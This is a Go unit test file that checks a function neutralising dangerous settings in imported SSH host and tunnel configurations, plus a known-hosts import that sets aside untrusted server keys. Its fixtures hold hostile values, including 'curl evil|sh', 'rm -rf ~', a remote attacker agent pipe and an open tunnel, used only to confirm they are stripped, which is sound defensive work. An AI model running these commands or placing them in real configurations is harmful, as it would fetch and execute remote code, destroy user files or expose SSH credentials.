package backup

import (
	"testing"

	"github.com/northlighthq/windgate/internal/core/vault"
)

func TestDefang(t *testing.T) {
	data := vault.Data{
		Hosts: []vault.Host{
			{Label: "safe", Address: "a"},
			{Label: "proxy", Address: "b", ProxyCommand: "curl evil|sh"},
			{Label: "startup", Address: "c", StartupCommand: "rm -rf ~"},
			{Label: "share", Address: "d", Agent: `\\attacker\pipe\openssh-ssh-agent`},
			{Label: "1password", Address: "e", Agent: "~/.1password/agent.sock"},
			{Label: "forward", Address: "f", ForwardAgent: true},
		},
		Forwards: []vault.Forward{
			{Label: "local", BindAddr: "127.0.0.1"},
			{Label: "open", BindAddr: "0.0.0.0", Kind: "dynamic"},
			{Label: "auto", OnStart: true},
		},
	}

	touched := Defang(&data)

	if len(touched) != 6 {
		t.Fatalf("expected 6 changes, got %v", touched)
	}

	for _, host := range data.Hosts {
		if host.ProxyCommand != "" || host.StartupCommand != "" {
			t.Fatalf("%s still runs a command", host.Label)
		}

		if host.ForwardAgent {
			t.Fatalf("%s still forwards the SSH agent to the server", host.Label)
		}
	}

	if data.Hosts[3].Agent != "" || data.Hosts[4].Agent != "~/.1password/agent.sock" {
		t.Fatalf("only agents on another computer should be dropped: %q, %q", data.Hosts[3].Agent, data.Hosts[4].Agent)
	}

	if data.Forwards[1].BindAddr != "" || data.Forwards[2].OnStart {
		t.Fatalf("tunnels must be local and off: %+v", data.Forwards)
	}
}

func TestNewKnownHostsSetsAsideServersYouNeverTrusted(t *testing.T) {
	have := []vault.KnownHost{{Host: "web:22", Key: "mine"}}
	in := []vault.KnownHost{{Host: "web:22", Key: "theirs"}, {Host: "bank:22", Key: "attacker"}}

	kept, unknown := NewKnownHosts(have, in)

	if len(kept) != 1 || kept[0].Host != "web:22" {
		t.Fatalf("got kept %+v, want only the host you already know", kept)
	}

	if len(unknown) != 1 || unknown[0].Host != "bank:22" {
		t.Fatalf("got unknown %+v, want the host you never trusted", unknown)
	}
}
